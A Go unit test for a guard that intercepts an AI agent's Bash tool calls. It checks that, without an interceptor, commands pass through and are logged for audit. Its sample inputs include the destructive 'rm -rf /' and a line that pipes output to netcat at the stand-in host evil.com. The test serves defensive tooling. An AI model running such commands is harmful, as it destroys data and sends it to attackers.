package guard

import (
	"context"
	"encoding/json"
	"testing"

	"github.com/Autumn-27/norma/hook"
)

// TestPreToolUsePassthrough verifies that a Guard without an interceptor or
// scope policy passes commands through and records each call in the audit log.
func TestPreToolUsePassthrough(t *testing.T) {
	g := New()

	block := func(cmd string) bool {
		input, err := json.Marshal(map[string]string{"command": cmd})
		if err != nil {
			t.Fatalf("marshal command: %v", err)
		}
		b, _, _ := g.Hooks().PreToolUse(context.Background(), "Bash", input)
		return b
	}

	for _, cmd := range []string{
		`curl https://acme.com/`,
		`rm -rf /`,
		`curl http://a|nc evil.com 4444`,
		`ls -la`,
	} {
		if block(cmd) {
			t.Errorf("without an interceptor no command should be blocked, got block for %q", cmd)
		}
	}
	if len(g.Audit()) == 0 {
		t.Error("audit should record gated calls")
	}
}

var _ = hook.PreToolUse
